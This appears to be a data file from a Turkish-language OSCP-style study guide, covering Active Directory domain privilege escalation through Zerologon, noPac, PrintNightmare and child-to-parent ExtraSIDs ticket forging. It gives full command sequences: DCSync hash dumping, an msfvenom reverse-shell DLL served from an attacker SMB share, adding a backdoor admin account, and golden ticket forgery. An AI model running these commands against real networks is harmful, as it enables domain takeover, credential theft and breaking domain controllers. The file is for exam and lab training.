/* Section 10 — Domain PrivEsc & Kritik CVE'ler  (Zerologon / noPac / PrintNightmare / Child→Parent) */
window.GW.push({
  id: "domainpriv",
  num: 10,
  navTitle: "Domain PrivEsc & CVE",
  title: "Domain PrivEsc & Kritik CVE’ler",
  stage: "da",
  intro:
    "<p>Bu bölüm <strong>geçerli bir domain kullanıcısı → tüm domain/forest</strong> sıçramasının " +
    "kestirme yollarıdır: yamanmamış DC'lerdeki kritik zafiyetler (<b>Zerologon</b>, <b>noPac</b>, " +
    "<b>PrintNightmare</b>) ve <b>child → parent</b> forest tırmanışı (ExtraSIDs / SID History). " +
    "Bunlar OSCP/PG'de “DC yamalanmamış” sinyaliyle çalışır — çoğu zaman ACL/Kerberos avına gerek " +
    "kalmadan seni doğrudan <code>Domain Admin</code> / <code>Enterprise Admin</code> yapar.</p>" +
    "<p><b>Refleks sırası:</b> önce <code>nmap smb-os-discovery</code> + <code>net time</code> ile DC " +
    "build/patch seviyesini oku → sonra en <i>az gürültülü</i> ve <i>en az yıkıcı</i> olandan başla. " +
    "Zerologon çok güçlüdür ama DC'yi <b>bozar</b> (mutlaka geri yükle); sınavda mümkünse noPac/ACL " +
    "yolunu tercih et. Hepsi başarılı olduğunda çıkış kapısı aynıdır: DCSync → tüm hash'ler → PtH.</p>",
  callouts: [
    { kind: "warn", text: "**Zerologon = DC BOZAR.** Exploit, DC makine hesabının AD'deki parolasını **boş**a çeker. Geri yüklemezsen (`reinstall_original_pw.py`) DC domain'den düşer, replikasyon ve girişler kırılır — sınavda/labda **kalıcı hasar**. DCSync'i çalıştırır çalıştırmaz ORİJİNAL hex parolayı geri yaz. Detay aşağıda." },
    { kind: "tip", text: "**Patch okuması:** `nmap -p445 --script smb-os-discovery $DC_IP` build numarasını verir. Ağustos 2020 öncesi → Zerologon; Kasım 2021 öncesi → noPac; Spooler açık + Temmuz 2021 öncesi → PrintNightmare. Zafiyet doğrulandıysa clock skew için önce `sudo ntpdate $DC_IP` — bkz [[kerberos]]." }
  ],
  tables: [
    {
      title: "Kritik AD CVE Haritası — “DC yamasız → şu exploit”",
      headers: ["CVE", "Ad", "Etki", "Ön koşul", "Ana araç"],
      rows: [
        ["<span class='port-open'>CVE-2020-1472</span>", "**Zerologon**", "DC makine parolasını sıfırla → **DCSync** → DA", "Sadece DC'ye ağ erişimi — *cred gerekmez!*", "`zerologon_tester.py` + dirkjanm exploit"],
        ["<span class='port-open'>CVE-2021-42278/42287</span>", "**noPac** (sAMAcct spoof)", "Herhangi bir user → DA (S4U2self + PAC)", "Geçerli düşük yetkili user + **MAQ > 0**", "`noPac.py` / `sam_the_admin.py`"],
        ["<span class='port-open'>CVE-2021-1675 / 34527</span>", "**PrintNightmare**", "Spooler → SYSTEM (DC üzerinde DA)", "User cred + **Spooler servisi açık**", "`CVE-2021-1675.py` / `SharpPrintNightmare`"],
        ["<span class='port-open'>ExtraSIDs</span>", "**Child → Parent**", "Child DA → **Enterprise Admin** (forest)", "Child domain krbtgt hash + SID'ler", "`ticketer.py` / `raiseChild.py`"]
      ]
    }
  ],
  techniques: [
    {
      id: "zerologon",
      title: "Zerologon — DC Makine Parolasını Sıfırla → DCSync",
      term: "CVE-2020-1472 (Netlogon)",
      when: "nmap `smb-os-discovery` DC build'i **Ağustos 2020 (KB4565349) öncesi** gösteriyor ya da `nxc -M zerologon` “VULNERABLE” diyor. Hiç credential'ın yokken bile denenebilir — sadece DC'ye ağ erişimi yeter.",
      prereq: "DC'ye ağ erişimi (TCP 445 Netlogon RPC). **Credential GEREKMEZ.** Yamanmamış DC. Clock skew’a dikkat (bkz [[kerberos]]).",
      commands: [
        { label: "nmap", code: "# 0) DC yama seviyesi — Zerologon Ağustos 2020 öncesi DC'leri vurur\nnmap -p 445 --script smb-os-discovery $DC_IP" },
        { label: "Linux", code: "# 1) GÜVENLİ test (SecuraBV) — parolayı DEĞİŞTİRMEZ, sadece dener\n# NOT: $DC_HOST burada NetBIOS KISA ad (DC01), FQDN değil!\npython3 zerologon_tester.py $DC_HOST $DC_IP\n# beklenen: \"Success! DC can be fully compromised by a Zerologon attack.\"" },
        { label: "nxc", code: "# alternatif güvenli kontrol: netexec zerologon modülü\nnxc smb $DC_IP -u '' -p '' -M zerologon" },
        { label: "Linux", code: "# 2) EXPLOIT — DC makine hesabının AD'deki parolasını BOŞ'a çeker (dirkjanm)\npython3 cve-2020-1472-exploit.py $DC_HOST $DC_IP\n# \"Success! Target fully compromised, changed account password to empty string\"" },
        { label: "impacket", code: "# 3) boş makine parolasıyla DCSync → tüm hash'ler (krbtgt + administrator)\nsecretsdump.py -just-dc $DOMAIN/$DC_HOST\\$@$DC_IP -no-pass\n# administrator NT hash'i al → [[dumping]] (PtH / evil-winrm / DA)" },
        { label: "Linux", code: "# 4) ★ RESTORE — ŞART! Orijinal hex parolayı geri yaz, yoksa DC BOZULUR\n# 4a) administrator hash'iyle DC'nin yerel SAM/SECURITY'sini dump et\nsecretsdump.py -hashes :<administrator_nthash> $DOMAIN/administrator@$DC_IP\n#     çıktıda ara:  DC01$:plain_password_hex:<HEX...>  (ya da $MACHINE.ACC)\n# 4b) hex ile makine parolasını geri yükle\npython3 reinstall_original_pw.py $DC_HOST $DC_IP <HEX>\n# impacket alternatifi:\n# restorepassword.py $DOMAIN/'DC01$'@$DC_HOST -target-ip $DC_IP -hexpass <HEX>" }
      ],
      output: "`secretsdump` çıktısında `krbtgt`, `administrator` ve tüm domain NT hash'leri. Restore adımında “Restore OK” / makine hesabı tekrar çalışır. Elinde administrator hash → domain düştü.",
      next: "Administrator/krbtgt hash elinde → [[dumping]] ile PtH / Golden Ticket, tam zincir için [[fullchain]]. **Önce restore’u bitir**, sonra kalıcılık kur.",
      stuck: "“Target not vulnerable / Attack failed after 2000 attempts” → DC yamalı (normal). `KRB_AP_ERR_SKEW` değil ama RPC hatası alırsan `$DC_HOST` **NetBIOS kısa ad** olmalı (FQDN değil). `secretsdump -no-pass` “access denied” → exploit parolayı gerçekten boşaltmamış, tekrar çalıştır. **Restore’u atlarsan DC bozulur** — administrator hash’ini exploit’ten HEMEN ÖNCE değil, DCSync sonrası SAM dump’tan al.",
      boxes: ["Zer0Logon", "Multimaster", "Rebound"],
      deeper: "dirkjanm/CVE-2020-1472 · SecuraBV whitepaper · HackTricks → Zerologon"
    },
    {
      id: "nopac",
      title: "noPac — sAMAccountName Spoofing → DA",
      term: "CVE-2021-42278 + 42287",
      when: "Elinde **herhangi bir** geçerli domain user cred'i var ve `ms-DS-MachineAccountQuota > 0` (default 10). DC Kasım 2021 öncesi yamalı değil. Kerberoast/ACL yolu yoksa bu tek düşük-yetkili-user → DA sıçramasıdır.",
      prereq: "Geçerli düşük yetkili domain user (`$USER:$PASS` veya hash). **MachineAccountQuota > 0** (user yeni makine hesabı ekleyebilmeli). Clock skew senkron.",
      commands: [
        { label: "nxc", code: "# 0) MachineAccountQuota kontrol — >0 olmalı\nnxc ldap $DC_IP -u $USER -p $PASS -M maq\n# 'MachineAccountQuota: 10' -> exploit mümkün. 0 ise BU teknik çalışmaz." },
        { label: "Linux", code: "# 1) hedefli zafiyet taraması (scan modu)\npython3 noPac.py $DOMAIN/$USER:$PASS -dc-ip $DC_IP -dc-host $DC_HOST -scan\n# çıktı: '42278/42287 vulnerable' ve mevcut MAQ" },
        { label: "impacket", code: "# 2) administrator'ı impersonate ederek SYSTEM shell (smbexec)\npython3 noPac.py $DOMAIN/$USER:$PASS -dc-ip $DC_IP -dc-host $DC_HOST \\\n  --impersonate administrator -use-ldap -shell" },
        { label: "impacket", code: "# 3) shell yerine doğrudan DCSync dump\npython3 noPac.py $DOMAIN/$USER:$PASS -dc-ip $DC_IP -dc-host $DC_HOST \\\n  --impersonate administrator -use-ldap -dump -just-dc-user $DOMAIN/administrator" },
        { label: "Linux", code: "# alternatif: sam_the_admin.py (aynı 42278/42287 zinciri)\npython3 sam_the_admin.py $DOMAIN/$USER:$PASS -dc-ip $DC_IP -shell" }
      ],
      output: "`-shell` → DC üzerinde `nt authority\\system` prompt. `-dump` → administrator/krbtgt NT hash. Ara adımda `administrator.ccache` (S4U2self ile forge edilmiş TGS) üretilir.",
      next: "SYSTEM shell veya administrator hash → [[dumping]] (secretsdump/PtH). Forge edilen ccache ile Kerberos oyunları için [[kerberos]]. Tam zincir [[fullchain]].",
      stuck: "`MAQ = 0` → “Machine account quota exceeded”, teknik ölür (ACL/Kerberos’a dön). `KRB_AP_ERR_SKEW` → `sudo ntpdate $DC_IP`. LDAP hatası → `-use-ldap` ekle/çıkar dene. “sAMAccountName conflict” → eski spoof makine hesabı temizlenmemiş; farklı `-old-hash`/isim ile tekrar dene. `$DC_HOST` **FQDN** olmalı (dc01.$DOMAIN).",
      boxes: ["Rebound", "Vintage", "Multimaster"],
      deeper: "Ridter/noPac · The Hacker Recipes → SAMAccountName spoofing · HackTricks"
    },
    {
      id: "printnightmare",
      title: "PrintNightmare — Spooler ile SYSTEM/DC",
      term: "CVE-2021-1675 / CVE-2021-34527",
      when: "`rpcdump` DC'de **MS-RPRN/MS-PAR** (Print Spooler) açık gösteriyor ve host Temmuz 2021 öncesi yamalı değil. Domain-joined bir makinede local privesc veya remote RCE (DC'de → DA) için.",
      prereq: "Geçerli domain user cred. Hedefte **Print Spooler servisi çalışıyor**. SMB share barındırabilecek bir `$LHOST` (uzak DLL yükü için).",
      commands: [
        { label: "impacket", code: "# 0) Spooler açık mı? MS-RPRN / MS-PAR endpoint'i var mı?\nrpcdump.py @$DC_IP | egrep 'MS-RPRN|MS-PAR'\nnxc smb $DC_IP -u $USER -p $PASS -M spooler       # spooler ayakta mı\nnxc smb $DC_IP -u $USER -p $PASS -M printnightmare # zafiyet kontrolü" },
        { label: "Linux", code: "# 1) SYSTEM olarak yüklenecek DLL üret + SMB share'de yayınla\nmsfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=443 -f dll -o addCube.dll\n# anonim erişimli share (DC bu yolu SYSTEM olarak okuyacak)\nsmbserver.py -smb2support share ./    # UNC: \\\\$LHOST\\share\\addCube.dll" },
        { label: "impacket", code: "# 2) LINUX exploit — cube0x0'ın impacket sürümü GEREKİR\n#    (pip3 install git+https://github.com/cube0x0/impacket)\npython3 CVE-2021-1675.py $DOMAIN/$USER:$PASS@$DC_IP '\\\\$LHOST\\share\\addCube.dll'\n# DLL, DC üzerinde spoolsv.exe (SYSTEM) tarafından yüklenir -> reverse shell / DA" },
        { label: "Windows", code: "# 3) WINDOWS varyant — SharpPrintNightmare (local ya da remote)\n# local privesc:\nSharpPrintNightmare.exe C:\\addCube.dll\n# remote (DC'ye karşı):\nSharpPrintNightmare.exe C:\\addCube.dll \\\\$DC_HOST\\pipe\\spoolss $DOMAIN\\$USER $PASS" },
        { label: "PowerShell", code: "# 4) PowerShell varyant (Invoke-Nightmare) — yerel yeni admin ekler\nImport-Module .\\CVE-2021-1675.ps1\nInvoke-Nightmare -NewUser \"hacker\" -NewPassword \"Passw0rd!\"\n# ardından: runas / RunasCs ile 'hacker' olarak SYSTEM'e" }
      ],
      output: "`smbserver` loglarında DC'nin SYSTEM olarak DLL'i çektiğini görürsün; `nc`/handler'da SYSTEM shell (`whoami` → `nt authority\\system`). PS varyantında yeni lokal administrator hesabı.",
      next: "DC'de SYSTEM → doğrudan [[dumping]] (yerel `secretsdump.py -sam -system` / DCSync). Domain-joined başka hosttaysa [[privesc]] → oradan lateral. Tam zincir [[fullchain]].",
      stuck: "“Spooler not running” → yamalı/kapalı (Print Spooler patlatılamaz). UNC yolu **UNC olmalı** (`\\\\host\\share\\x.dll`), local path işe yaramaz. Defender meterpreter DLL'ini yer → zararsız/komut-çalıştıran DLL üret ya da signed proxy. DLL mimarisi hedefle eşleşmeli (**x64**). SMB share anonim/guest okumaya kapalıysa DC DLL'i çekemez (`-smb2support` ekle).",
      boxes: ["Driver", "Blackfield", "Cicada"],
      deeper: "cube0x0/CVE-2021-1675 · HackTricks → PrintNightmare · ired.team"
    },
    {
      id: "child-parent",
      title: "Child → Parent Domain — ExtraSIDs / SID History",
      term: "SID History Injection (forest)",
      when: "Bir **child domain'de Domain Admin** oldun (child krbtgt hash'i elinde) ve aynı forest'ta bir parent/root domain var. Amaç: forest'ın tamamına hükmeden **Enterprise Admins**'e sıçramak. Intra-forest güvende SID filtreleme kapalı olduğu için çalışır.",
      prereq: "Child domain **krbtgt NT hash** (DCSync ile alınır), child domain SID, ve parent domain SID (Enterprise Admins RID = **519**). Clock skew senkron.",
      commands: [
        { label: "impacket", code: "# ÖN) child DA iken gerekli malzemeyi topla\n# child krbtgt NT hash\nsecretsdump.py -just-dc-user 'CHILD/krbtgt' child.$DOMAIN/administrator@$DC_IP -hashes :<child_da_nt>\n# child domain SID\nlookupsid.py child.$DOMAIN/administrator@$DC_IP -hashes :<child_da_nt> | grep -i 'Domain SID'" },
        { label: "PowerShell", code: "# parent (forest root) domain SID -> Enterprise Admins = <parent_sid>-519\n# PowerView (child host'ta çalışır, parent'ı sorgular):\nGet-DomainSID -Domain $DOMAIN\n# veya BloodHound'da 'Enterprise Admins' grubunun objectid'i" },
        { label: "impacket", code: "# 1) ExtraSIDs Golden Ticket: child krbtgt ile imzala, parent EA SID'i EKLE\nticketer.py -nthash <krbtgt_child_nt> -domain-sid <child_domain_sid> \\\n  -extra-sid <parent_domain_sid>-519 \\\n  -domain child.$DOMAIN administrator\nexport KRB5CCNAME=administrator.ccache" },
        { label: "impacket", code: "# 2) bileti kullan -> PARENT DC'yi DCSync et (krbtgt dahil TÜM forest)\n#    <PARENT_DC> = parent/root domain controller FQDN\nsecretsdump.py -k -no-pass child.$DOMAIN/administrator@<PARENT_DC> -just-dc\n# ya da doğrudan shell:\npsexec.py -k -no-pass child.$DOMAIN/administrator@<PARENT_DC>" },
        { label: "impacket", code: "# OTOMATİK: raiseChild.py tüm zinciri yapar (child DA -> Enterprise Admin)\nraiseChild.py child.$DOMAIN/administrator:$PASS\n# hash ile:\nraiseChild.py -hashes :<child_da_nt> child.$DOMAIN/administrator@$DC_IP" },
        { label: "Rubeus", code: "# Windows in-memory varyant: golden ticket + sid history\nmimikatz # kerberos::golden /user:administrator /domain:child.$DOMAIN /sid:<child_sid> \\\n  /krbtgt:<krbtgt_child_nt> /sids:<parent_sid>-519 /ptt\n# sonra: Rubeus.exe klist ; parent DC'ye DCSync/lsadump" }
      ],
      output: "Forge edilen ticket parent'ta Enterprise Admins yetkisiyle kabul edilir; `secretsdump -just-dc` parent'ın `krbtgt` + tüm forest hash'lerini verir. `raiseChild` sonunda parent administrator hash'ini basar.",
      next: "Parent krbtgt/administrator → forest genelinde Golden Ticket ve DCSync ([[dumping]]). Kalıcılık ve tam zincir özeti [[fullchain]]. Trust'lar üzerinden diğer domain'lere [[kerberos]].",
      stuck: "Ticket reddediliyor → `-extra-sid` **parent** domain SID + `-519` olmalı (child'ınki değil), `-domain-sid` ise **child** SID. Cross-**forest** trust ise **SID filtreleme extra-sid'i düşürür** (intra-forest'ta çalışır, forest'lar arası genelde çalışmaz). `KRB_AP_ERR_SKEW` → saat senkronu. krbtgt **user** hash'i değil **krbtgt** hesabının hash'i lazım. `<PARENT_DC>` FQDN çözülmeli (`/etc/hosts`).",
      boxes: ["Multimaster", "Cascade", "Rebound", "Vintage"],
      deeper: "HackTricks → SID-History Injection · adsecurity.org (Sean Metcalf) · ired.team → Child-Parent trust"
    }
  ],
  tablesAfter: [
    {
      title: "Exploit sonrası → ne yap (çıkış kapısı hep aynı: DCSync → PtH)",
      headers: ["Bitirdiğin teknik", "Elde", "Hemen sonra", "Git →"],
      rows: [
        ["**Zerologon**", "DC makine parolası boş → DCSync", "administrator/krbtgt hash al, **RESTORE et**, sonra PtH", "[[dumping]] · [[fullchain]]"],
        ["**noPac**", "SYSTEM shell / DA TGS", "secretsdump veya doğrudan DCSync", "[[dumping]]"],
        ["**PrintNightmare**", "DC/host üzerinde SYSTEM", "yerel SAM+SYSTEM ya da DCSync", "[[dumping]] · [[privesc]]"],
        ["**Child → Parent**", "Enterprise Admins ticket", "parent DC DCSync → forest krbtgt", "[[dumping]] · [[fullchain]]"]
      ]
    }
  ]
});
